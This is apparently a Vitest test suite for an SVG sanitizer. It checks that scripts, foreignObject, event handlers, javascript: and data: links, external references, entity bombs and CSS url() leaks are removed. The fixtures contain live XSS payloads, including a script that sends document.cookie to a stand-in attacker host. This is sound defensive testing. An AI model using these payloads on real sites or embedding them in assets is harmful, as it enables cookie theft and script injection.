import { describe, it, expect } from "vitest";
import { sanitizeSvg } from "@/lib/media/svg-sanitizer";

describe("Step 165: SVG Sanitize Pipeline", () => {
  it("allows safe, well-formed SVGs and preserves shapes, paths, and attributes", () => {
    const cleanSvg = `
      <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100" width="100" height="100">
        <circle cx="50" cy="50" r="40" fill="#3b82f6" />
        <rect x="10" y="10" width="30" height="30" fill="#10b981" />
        <path d="M 10 80 Q 52.5 10, 95 80 T 180 80" stroke="black" fill="transparent"/>
        <text x="20" y="50" font-family="sans-serif" font-size="12" fill="white">Que System</text>
      </svg>
    `.trim();

    const result = sanitizeSvg(cleanSvg);
    expect(result.valid).toBe(true);
    expect(result.removedThreats).toHaveLength(0);
    expect(result.sanitizedSvg).toContain("<circle");
    expect(result.sanitizedSvg).toContain("<rect");
    expect(result.sanitizedSvg).toContain("<path");
    expect(result.sanitizedSvg).toContain("Que System");
  });

  it("strips executable <script> tags and their contents", () => {
    const attackSvg = `
      <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100">
        <circle cx="50" cy="50" r="40" fill="red" />
        <script type="text/javascript">
          alert(document.cookie);
        </script>
        <script>window.location='https://attacker.invalid/?steal=' + document.cookie</script>
      </svg>
    `;

    const result = sanitizeSvg(attackSvg);
    expect(result.valid).toBe(true);
    expect(result.sanitizedSvg).not.toContain("<script");
    expect(result.sanitizedSvg).not.toContain("alert");
    expect(result.sanitizedSvg).not.toContain("document.cookie");
    expect(result.sanitizedSvg).not.toContain("attacker.invalid");
    expect(result.removedThreats.some((t) => t.includes("script"))).toBe(true);
  });

  it("strips <foreignObject> tags preventing HTML/XSS injection", () => {
    const attackSvg = `
      <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100">
        <foreignObject width="100" height="100">
          <body xmlns="http://www.w3.org/1999/xhtml">
            <iframe src="https://evil.invalid"></iframe>
            <div onclick="alert(1)">Click for prize</div>
          </body>
        </foreignObject>
        <rect width="10" height="10" />
      </svg>
    `;

    const result = sanitizeSvg(attackSvg);
    expect(result.valid).toBe(true);
    expect(result.sanitizedSvg).not.toContain("<foreignObject");
    expect(result.sanitizedSvg).not.toContain("iframe");
    expect(result.sanitizedSvg).not.toContain("evil.invalid");
    expect(result.sanitizedSvg).toContain("<rect");
    expect(result.removedThreats.some((t) => t.includes("foreignobject"))).toBe(true);
  });

  it("strips all inline event handlers (onload, onclick, onerror, onmouseover, etc.)", () => {
    const attackSvg = `
      <svg xmlns="http://www.w3.org/2000/svg" onload="alert('pwned')" onerror="alert('err')">
        <circle cx="50" cy="50" r="40" onclick="evilAction()" onmouseover="stealTokens()" />
        <path d="M 0 0" onfocusin="pwn()" onanimationstart="bad()" />
      </svg>
    `;

    const result = sanitizeSvg(attackSvg);
    expect(result.valid).toBe(true);
    expect(result.sanitizedSvg).not.toContain("onload");
    expect(result.sanitizedSvg).not.toContain("onerror");
    expect(result.sanitizedSvg).not.toContain("onclick");
    expect(result.sanitizedSvg).not.toContain("onmouseover");
    expect(result.sanitizedSvg).not.toContain("onfocusin");
    expect(result.sanitizedSvg).not.toContain("onanimationstart");
    expect(result.sanitizedSvg).not.toContain("evilAction");
  });

  it("strips dangerous href protocols (javascript:, vbscript:, data:)", () => {
    const attackSvg = `
      <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
        <a href="javascript:alert(1)">
          <text>Click me</text>
        </a>
        <a xlink:href="javascript:doEvil()">
          <text>Click me 2</text>
        </a>
        <a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">
          <text>Click me 3</text>
        </a>
        <a href="https://example.com/safe">
          <text>Safe link</text>
        </a>
      </svg>
    `;

    const result = sanitizeSvg(attackSvg);
    expect(result.valid).toBe(true);
    expect(result.sanitizedSvg).not.toContain("javascript:alert(1)");
    expect(result.sanitizedSvg).not.toContain("javascript:doEvil()");
    expect(result.sanitizedSvg).not.toContain("data:text/html");
    expect(result.sanitizedSvg).toContain("https://example.com/safe");
  });

  it("strips <use> tags to prevent reference exploitation", () => {
    const attackSvg = `
      <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
        <defs>
          <g id="shape"><circle cx="5" cy="5" r="5"/></g>
        </defs>
        <use xlink:href="#shape" x="10" y="10" />
        <use href="https://attacker.invalid/vector.svg#exploit" />
      </svg>
    `;

    const result = sanitizeSvg(attackSvg);
    expect(result.valid).toBe(true);
    expect(result.sanitizedSvg).not.toContain("<use");
    expect(result.sanitizedSvg).not.toContain("attacker.invalid");
    expect(result.removedThreats.some((t) => t.includes("<use>"))).toBe(true);
  });

  it("strips CDATA script wrappers and entity declarations (billion laughs)", () => {
    const attackSvg = `
      <?xml version="1.0"?>
      <!DOCTYPE svg [
        <!ENTITY lol "lol">
        <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
      ]>
      <svg xmlns="http://www.w3.org/2000/svg">
        <![CDATA[
          <script>alert("cdata attack");</script>
        ]]>
        <text>&lol2;</text>
      </svg>
    `;

    const result = sanitizeSvg(attackSvg);
    expect(result.valid).toBe(true);
    expect(result.sanitizedSvg).not.toContain("<!DOCTYPE");
    expect(result.sanitizedSvg).not.toContain("<!ENTITY");
    expect(result.sanitizedSvg).not.toContain("cdata attack");
    expect(result.sanitizedSvg).not.toContain("<script");
  });

  it("strips CSS url() expressions and behaviors from styles", () => {
    const attackSvg = `
      <svg xmlns="http://www.w3.org/2000/svg">
        <style>
          .exploit { background: url('javascript:alert(1)'); }
          .leak { background: url('https://attacker.invalid/token'); }
        </style>
        <rect class="exploit" style="background: url(javascript:alert(2));" width="10" height="10" />
      </svg>
    `;

    const result = sanitizeSvg(attackSvg);
    expect(result.valid).toBe(true);
    expect(result.sanitizedSvg).not.toContain("javascript:alert(1)");
    expect(result.sanitizedSvg).not.toContain("attacker.invalid");
    expect(result.sanitizedSvg).not.toContain("javascript:alert(2)");
  });

  it("rejects non-SVG content or invalid roots", () => {
    expect(sanitizeSvg("").valid).toBe(false);
    expect(sanitizeSvg("<html><body>Not an svg</body></html>").valid).toBe(false);
    expect(sanitizeSvg("plain text").valid).toBe(false);
  });
});
